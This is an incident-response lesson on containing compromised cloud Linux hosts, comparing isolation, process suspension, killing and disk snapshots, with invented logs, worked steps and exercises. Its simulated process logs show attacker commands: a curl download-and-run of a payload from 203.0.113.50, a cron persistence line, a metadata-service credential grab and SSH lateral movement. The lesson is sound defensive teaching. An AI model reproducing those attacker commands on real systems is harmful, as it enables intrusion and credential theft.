## Host Containment Options and Side Effects

### Advance Organizer

**Where you are.** You have declared an incident and you know what to capture first. Now you have to stop the attacker from doing more on a machine. This unit assumes Linux virtual machines in a cloud.

**What you bring:**

- **Volatile evidence:** memory and live connections vanish first, so capture them before an action can destroy them.
- **Persistence:** cron jobs, services and SSH keys can outlive the process that created them.
- **Flow records:** they show who talked to whom, when and how many bytes, but not the content.

**The problem.** Every containment action stops some things, destroys or keeps some evidence, and breaks some legitimate work. Ask three questions before you act:

1. What can the attacker **still do**?
2. What evidence **survives**?
3. What **service breaks**?

Two terms used below: an **implant** is an attacker's program left running on your machine, and its **command server** is the attacker's computer that it contacts for instructions.

> [!question] Entry Prediction  
> An unknown program on web server `web-07` calls an outside address every 60 seconds. A colleague says, "Kill the process and shut the machine down. Problem solved."
>
> Write down one thing the attacker might **still** be able to do, and one piece of evidence this plan **destroys**.

> [!check]- Answer & Why  
> **Still possible:** use anything already copied off the machine, such as a credential; act from another machine already reached; come back at the next boot through a persistence entry.
>
> **Destroyed:** the program's memory, its open connections, and any files held only in memory.
>
> **Why:** killing and shutting down act on *this process* and *this machine*. They cannot affect things that no longer depend on either one.

---

### Concrete-to-Abstract Model

#### The case: three sources, one intrusion

These records are invented and simplified. All times are UTC on the same day, and it is now **09:24**.

**Source A: process and connection events on `web-07` (10.0.1.7)**

```text
09:13:58 pid=4401 ppid=2210(web app) uid=www-data exec /bin/sh -c "..."
09:14:02 pid=4405 ppid=4401 exec curl -so /dev/shm/.u http://203.0.113.50/u
09:14:09 pid=4412 ppid=4401 exec /dev/shm/.u
09:14:10 pid=4412 connect 203.0.113.50:443
09:15:03 pid=4430 ppid=4412 exec cp /dev/shm/.u /var/tmp/.cache/sync
09:15:05 pid=4433 ppid=4412 exec crontab -   new line: 25 * * * * /var/tmp/.cache/sync
09:15:12 pid=4412 unlink /dev/shm/.u
09:15:40 pid=4450 ppid=4412 exec curl http://169.254.169.254/.../security-credentials/web-app-role
09:19:40 pid=4471 ppid=4412 exec ssh -i /opt/app/deploy_key deploy@10.0.2.15
```

`/dev/shm` is a folder that lives in memory, not on disk. `unlink` deletes a file's name; a program already running from that file keeps running. The address `169.254.169.254` is the instance metadata service, which hands the machine its temporary cloud credential.

**Source B: cloud API audit log**

```text
09:16:30 ListBuckets  identity=web-app-role/i-web07  sourceIP=198.51.100.77
09:17:02 AssumeRole   identity=web-app-role/i-web07  target=backup-reader  sourceIP=198.51.100.77
```

**Source C: flow records**

```text
09:14:10  10.0.1.7  -> 203.0.113.50:443
09:15:11  10.0.1.7  -> 203.0.113.50:443
09:16:09  10.0.1.7  -> 203.0.113.50:443
09:17:09  10.0.1.7  -> 203.0.113.50:443
09:19:40  10.0.1.7  -> 10.0.2.15:22
09:21:03  10.0.2.15 -> 203.0.113.99:443
```

The first four gaps are 61, 58 and 60 seconds: a median of 60 s with jitter of 1 s. That rhythm is beaconing, and you will use it later to check your containment.

#### The structure: where the attacker can act from

```mermaid
flowchart LR
  C2["Command server<br/>203.0.113.50"]
  subgraph W["web-07"]
    P["Implant 4412<br/>memory and sockets"]
    D["Disk: cron line<br/>and program copy"]
  end
  subgraph B["batch-02 (10.0.2.15)"]
    K["Attacker session<br/>and program"]
  end
  C3["Second server<br/>203.0.113.99"]
  OFF["Attacker machine<br/>198.51.100.77"]
  API["Cloud API"]
  P <--> C2
  D -. "relaunches at minute 25" .-> P
  P -- "SSH with found key" --> K
  K <--> C3
  P -. "credential copied out" .-> OFF
  OFF --> API
```

The intrusion started on one machine but is no longer confined to it. Moving from one machine to another like this is called **lateral movement**.

#### Option 1: Network isolation

**Network isolation** means changing network rules so a host can exchange traffic only with a short **allow list**, typically the responder's workstation and the log collector.

*Where* you enforce it matters:

- **Outside the host** (cloud firewall, hypervisor, network switch): software on the host cannot edit the rule, assuming the attacker does not control the cloud permissions that manage it.
- **Inside the host** (its own firewall): an attacker with root can remove it.

Side effects to check:

- **Old connections may survive.** Some firewalls remember connections already open and let them continue after a rule change.
- **Some paths may not be filtered.** On AWS, for example, the usual network firewall rules do not filter the provider's DNS resolver or the metadata service. DNS tunneling through that resolver needs a separate control.
- **Your own telemetry can stop.** If the log collector is not on the allow list, the host goes silent and your silent-source heartbeat fires.
- **Local activity continues.** Processes, cron and file changes carry on.

#### Option 2: Process suspension versus termination

A **signal** is a short instruction delivered to a process through the operating system's core (the kernel).

**Suspension** pauses a process (`SIGSTOP`; `SIGCONT` resumes it). **Termination** ends it.

|  | Suspend (`SIGSTOP`) | Terminate (`SIGKILL`) |
| --- | --- | --- |
| Runs any more instructions? | No, until resumed | No, ever |
| Memory | Kept | Released, treat as lost |
| Open files and sockets | Stay open | Closed |
| Can the program block it? | No | No |
| Children | Keep running | Keep running, get a new parent |

A plain `kill` sends `SIGTERM`, which a program *can* catch. An implant could use that moment to delete files.

A suspended process's sockets stay open because the kernel, not the paused program, maintains them. The far end may see a live connection for some time.

#### Option 3: Disk snapshot

A **disk snapshot** is a copy of a disk volume as it was at one moment, made by the cloud or virtualization layer.

| Captured | Not captured |
| --- | --- |
| Cron entries, service files, SSH keys | Process memory |
| Programs and logs saved on that volume | Process list and open connections |
|  | Memory-backed folders such as `/dev/shm` |
|  | Writes not yet flushed to disk, and other volumes |

A snapshot **preserves evidence but contains nothing**. The attacker carries on exactly as before.

#### The invariant

> **An action removes only the attacker abilities that depend on the thing you acted on.** It destroys the evidence stored in that thing, and it breaks the legitimate work that depends on it.

| Action | Attacker can still | Evidence that survives | What breaks |
| --- | --- | --- | --- |
| Isolate host | Run local code; use other hosts and copied credentials; use unfiltered paths | Memory, processes, disk; some connections may drop | All the host's network work except the allow list |
| Suspend process | Use other processes, persistence, other hosts | That process's memory, files, sockets | That program; callers wait and time out |
| Kill process | Relaunch it; use everything else | Disk; that process's memory is gone | That program; its connections close |
| Snapshot disk | Everything | That volume at that moment | Normally nothing |
| Power off VM | Use other hosts and copied credentials; return at boot | Disk, but not memory | The whole host |
| Delete ("terminate") VM | Use other hosts and copied credentials | Only what you saved elsewhere; the root disk is often deleted by default | The whole host |

---

### Worked -> Faded Practice + Misconception Repair

#### Worked example: containing `web-07` at 09:24

`web-07` is one of three web servers. Each handles at most 400 requests per second, and current load is 900.

**Step 1: Record the quick volatile view (seconds).** Save the process list with start times and the socket list to a separate evidence volume.

```bash
ps -eo pid,ppid,lstart,user,cmd > /mnt/evidence/ps.txt
ss -tanp > /mnt/evidence/sockets.txt   # run as root to see owning processes
```

*Why:* isolation may disturb connections. Start times also confirm that PID 4412 is still the process you saw at 09:14:09, not a reused number.

**Step 2: Isolate at the cloud firewall,** allowing only the responder and log collector.

*Why:* this covers every process on the host, including ones you have not found.

*What breaks:* the two other servers handle 800 requests per second, so 100 of 900 (about 11%) go unserved at this load.

**Step 3: Suspend the attacker's processes and the cron daemon.**

```bash
kill -STOP 4412 4471                 # implant and its SSH child
kill -STOP "$(pidof cron)"           # named crond on some systems
```

*Why:* pausing 4412 does not pause its child 4471. The cron line fires at **09:25**, one minute from now, and would start a fresh copy.

*What breaks:* every scheduled job on this host pauses, including legitimate ones.

**Step 4: Capture memory, then the running program.**

```bash
cp /proc/4412/exe /mnt/evidence/implant.bin
sha256sum /mnt/evidence/implant.bin
```

*Why:* neither the firewall rule nor the pause erased memory, so this slower work can safely follow. `/proc/4412/exe` still gives you the program although its `/dev/shm` name was deleted.

**Step 5: Snapshot every attached disk.** This keeps the cron line and the program copy for analysis. Removing them belongs to eradication.

#### Check that it worked

Write the check as one narrow rule instead of browsing every log:

```yaml
id: contained-host-still-talking
select:
  event: flow
  src_host: web-07
  event_time: after_isolation
exclude:
  dst: [responder, log_collector]
interpret:
  ACCEPT: an isolation gap or a surviving connection
  REJECT: something on the host is still trying to connect
```

Before Step 3, expect a `REJECT` to `203.0.113.50` about every 60 seconds. After Step 3, that rhythm should stop. If it returns, something else is running.

Two limits apply. Flow records arrive late, so an empty result at 09:26 is not yet proof; check how far ingestion has caught up in event time. Some paths, such as AWS's own DNS resolver and metadata service, do not appear in its network flow logs at all.

#### Misconception repair: "We isolated (or killed) the host, so the attacker is gone"

After all five steps, the attacker **still has**:

- A foot on `batch-02`, with its own route to `203.0.113.99`.
- A copied `web-app-role` credential used from `198.51.100.77`, plus the `backup-reader` session obtained with it. Those calls never pass through `web-07`. Handle them as a separate task now; the next unit covers how.
- A cron line on `web-07`'s disk that becomes active again if cron resumes or the machine reboots.

**Why "kill it first" is worse:** `kill -9 4412` at 09:24 destroys its memory, leaves child 4471 running, and the cron line relaunches the program at 09:25.

Two related shortcuts also fail:

| Shortcut | Why it fails here |
| --- | --- |
| "Block `203.0.113.50` and the file's hash." | `batch-02` already uses `.99`. Addresses and hashes sit low on the Pyramid of Pain because they are cheap to change. |
| "Turn on all logging to see if we're safe." | Volume is not an answer. You need known fields, a time boundary and the earlier rhythm to compare against. |

#### Faded practice: your turn on `batch-02`

> [!question] Contain `batch-02` without losing today's billing export
>
> 
>
```text
09:00:00 pid=6001 ppid=1    exec /opt/billing/export   (writes to database 10.0.3.5:5432)
09:19:40 sshd: accepted key for deploy from 10.0.1.7
09:19:41 pid=7788 ppid=7781(sshd) auid=deploy ses=88 /bin/bash
09:20:15 pid=7788 wrote /home/deploy/.ssh/authorized_keys   (key added)
09:21:02 pid=7790 ppid=7788 auid=deploy ses=88 exec /tmp/.k
09:21:03 pid=7790 connect 203.0.113.99:443
```
>
> The export must finish today. The quick volatile record is already saved. Fill the blanks:
>
> 1. Suspend PIDs ______ and leave PID ______ running.
> 2. Allow list: ______
> 3. After this, the attacker can still ______
> 4. Evidence that survives: ______
> 5. What breaks: ______

> [!check]- Answer & Why
>
> 1. **Suspend 7788 and 7790; leave 6001.** The first two descend from the attacker's SSH session. An ancestry walk shows the export does not.
> 2. **Responder, log collector, and `10.0.3.5:5432` only.** This blocks `.99` and new SSH from anywhere but the responder, while the export keeps its one dependency.
> 3. **Use the cloud credential elsewhere, and use anything on `batch-02` you have not found, within the allowed paths.** The database path is a risk you are knowingly leaving open, so say so in the plan and watch it. The added key also remains on disk.
> 4. **Memory and sockets of the suspended processes, and the disk.** Capture memory, then snapshot.
> 5. **Every other network job on `batch-02`, including normal SSH deployments.**
>
> **Boundary:** if the attacker had gained root or altered the export program, "leave 6001 running" would no longer be defensible, because the legitimate process could not be trusted.

#### Rehearsing this for a whole company: should isolation be automatic?

Suppose a detection rule fires 10 times a day and each alert automatically isolates a host.

| Precision | Real incidents isolated per day | Healthy hosts isolated per day |
| --- | --- | --- |
| 30% | 3 | 7 |
| 95% | 9.5 on average | 0.5 on average |

The same action has very different side effects depending on the rule that triggers it. Before automating, measure precision on representative data and decide which hosts need a person's approval.

---

### Exit Check (Production & Transfer)

> [!question] A different kind of damage  
> At 13:05 on file server `fs-01`:
>
> 
>
```text
13:02:00 pid=3310 ppid=1 uid=root exec /usr/local/bin/idx   (service idx.service, Restart=always)
13:02:05 onward: pid 3310 renames files in /srv/share to *.lk and rewrites them, 200 per minute
flows since 13:02: only the usual file-share clients
```
>
> A colleague proposes: "Isolate it, capture memory for 10 minutes, then kill the process."
>
> 1. **Explain** the flaw, with a number.
> 2. **Produce** your own actions in order.
> 3. For your main action, state what the attacker can still do, what survives and what breaks.
> 4. Why is taking a snapshot not enough?

> [!check]- Answer & Why
>
> 1. **Isolation does not stop local file rewriting.** During a 10-minute capture, about 200 × 10 = **2,000 more files** are damaged. Killing afterwards also triggers `Restart=always`, so the service manager starts it again.
> 2. Confirm PID and start time, and save the quick process and socket view (seconds). Then **suspend 3310** at once, along with any children. Isolate outside the host, allowing the responder and collector. Capture memory and the program file, then snapshot all volumes, including the one holding the share.
> 3. **Suspension:** the attacker still has root-level changes made earlier, any other processes, and whatever exists on other machines. **Survives:** the memory of 3310, which *may* hold encryption key material, plus its open files. **Breaks:** only that program directly. Your added isolation is what takes the file share offline.
> 4. A snapshot copies the disk at one moment. The process **keeps damaging files** afterwards, and the snapshot holds no process memory.
>
> **Why suspension comes first here:** the harm is local and happening now, and suspension stops it while keeping memory. A suspended process has not exited, so the automatic restart is not triggered. Isolation is still needed because a root-level attacker may have other ways back in. The host's own firewall cannot be trusted for that.

---

### Retention Anchors

**Core primitives**

- **Network isolation:** cuts a host off except for an allow list.
- **Suspension:** execution pauses, state stays.
- **Termination:** execution ends, in-memory state is lost.
- **Disk snapshot:** preserves one volume at one moment and stops nothing.

**Causal edges**

- Outside enforcement → host software cannot edit the rule.
- Kill → memory lost, while children and persistence remain.
- Data or credentials copied off the host → host actions no longer reach them.
- Isolation without a collector exception → your evidence stream goes dark.

**Boundary conditions**

- Isolation may leave old connections or unfiltered provider paths. Verify it.
- Local damage in progress calls for suspension, not isolation alone.
- An implant could react to losing contact. If you suspect that, suspend before isolating.
- "No new records" means little until ingestion has caught up.

**Carry this question:** *What does the attacker have that does not depend on the thing I am about to touch?*
